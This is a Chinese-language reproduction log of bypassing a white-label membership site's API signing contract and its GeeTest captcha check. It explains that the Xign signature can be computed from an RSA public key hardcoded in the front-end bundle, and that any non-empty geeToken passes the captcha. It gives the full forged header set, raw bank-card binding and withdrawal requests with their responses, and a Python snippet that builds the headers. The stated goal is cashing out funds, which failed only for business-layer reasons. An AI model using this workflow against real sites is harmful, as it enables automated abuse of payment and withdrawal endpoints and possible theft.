# 白标会员站「接口加密/签名契约」+ geeToken 人机校验 双绕过（实测复现记录）

## 0. 结论
- 「接口加密/签名契约」= 请求头形态检查（缺头返回 500EX / 285297EX 一类拦截码），不是真正的验签。
- 补齐全套头即可放行写接口：version / client-type / device-id / finger-id / timestamp / Xign / x-request-source / lang。
- Xign = base64(RSA-1024-PKCS1v1.5(str(unix_sec)))，公钥硬编码在前端 bundle → 完全离线可算。
- geeToken（极验 4 票据）= 只要非空即被视为「已通过人机校验」；不传才返回 code:20006 挑战。

## 1. 请求头（实测可用的完整集合）
```
Authorization: <ACCESS_TOKEN_WEB>            # localStorage 里的会员 JWT
version: 5.6.12.0                            # 前端写死，随 bundle 版本变化
client-type: web
device-id: <localStorage ACCESS_UUID>
finger-id: GEE3-01-c3f4a6bb3efcefcf9caaf6844ac59616eab3c2b4a59ca4b5d5db6959f94003cf
timestamp: <13 位毫秒时间戳>
Xign: <base64(RSA1024(str(unix_sec)))>       # 注意单位：秒
x-request-source: https://<目标域名>
lang: zh-CN
Content-Type: application/x-www-form-urlencoded
```

## 2. 密钥与算法
- Xign / cashPassword：RSA-1024，PKCS#1 v1.5，公钥 pem 硬编码在 bundle（如 pub1024.pem）。
- 服务端 20006 挑战里的 data：RSA-2048 密文（加密的极验 appId），可用 bundle 里硬编码的 2048 私钥（rsa_private.pem）离线解密。两把密钥不是同一对（modulus 不同），别混用。
- 极验 appId 拿到后可去跑真实极验；但本例不需要——geeToken 任意非空即可。

## 3. 对照实验（原始回显）
会话基线：
```
GET /api/user/info  (带全套头)
→ 200 {"code":0,...,"userType":"M","balance":0.0,"bankcardCount":0,"virtualCurrencyCount":0}
```
（前端「虚拟币」tab 显示「最多支持添加0个虚拟币账户」，与接口一致）

### 3.1 bindCard —— geeToken 缺失 → 挑战
```
POST /api/user/v2/bindCard
cardNo=6222021234567890123&bankName=中国工商银行&bankValue=ICBC&cardHolder=张三丰&cashPassword=<base64(RSA1024('987654'))>&type=B
→ 200 {"code":20006,"data":"<RSA-2048 密文>"}
```
用 rsa_private.pem 解 data → 32 字节极验 appId。

### 3.2 bindCard —— geeToken=undefined → 进业务层
```
... 同上追加 &geeToken=undefined
→ 200 {"code":400,"message":"不允许绑定银行卡账户,请联系客服！","succeed":false}
```
geeToken 换成 'null' / '0' / '{}' / 'x' 结果一致。

### 3.3 withdrawType=V
```
POST /api/withdraw/v2/save
withdrawType=V&bankId=0&cashMoney=100&cashPassword=<base64(RSA1024('987654'))>&geeToken=undefined
→ 200 {"code":400,"message":"会员取款虚拟账户不存在","succeed":false}
```

### 3.4 withdrawType=B
```
POST /api/withdraw/v2/save
withdrawType=B&bankId=1&cashMoney=100&cashPassword=<base64(RSA1024('987654'))>&geeToken=undefined
→ 200 {"code":400,"message":"银行卡提现已关闭！","succeed":false}
```

## 4. 判定
- 全链路卡点是「业务层」：余额 0 / 无绑卡 / 无虚拟收款账户 / 银行卡通道全站关闭。
- 验证码与接口加密契约这两道门槛均已不构成阻力，属 medium（可被脚本化调用写接口，但无资金可动）。
- 出金结论：**未成功**，卡在账户资产面与通道开关，不是卡在验证码。

## 5. 复现脚本要点（python）
```python
import base64, time
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
pub = serialization.load_pem_public_key(open('pub1024.pem','rb').read())
enc = lambda d: base64.b64encode(pub.encrypt(d, padding.PKCS1v15())).decode()
H = {"Authorization": TOKEN, "version": "5.6.12.0", "client-type": "web",
     "device-id": UUID, "finger-id": FINGER, "timestamp": str(int(time.time()*1000)),
     "Xign": enc(str(int(time.time())).encode()), "x-request-source": BASE, "lang": "zh-CN"}
```
Xign 可用固定旧时间戳复用（服务端未见严格时间窗校验）。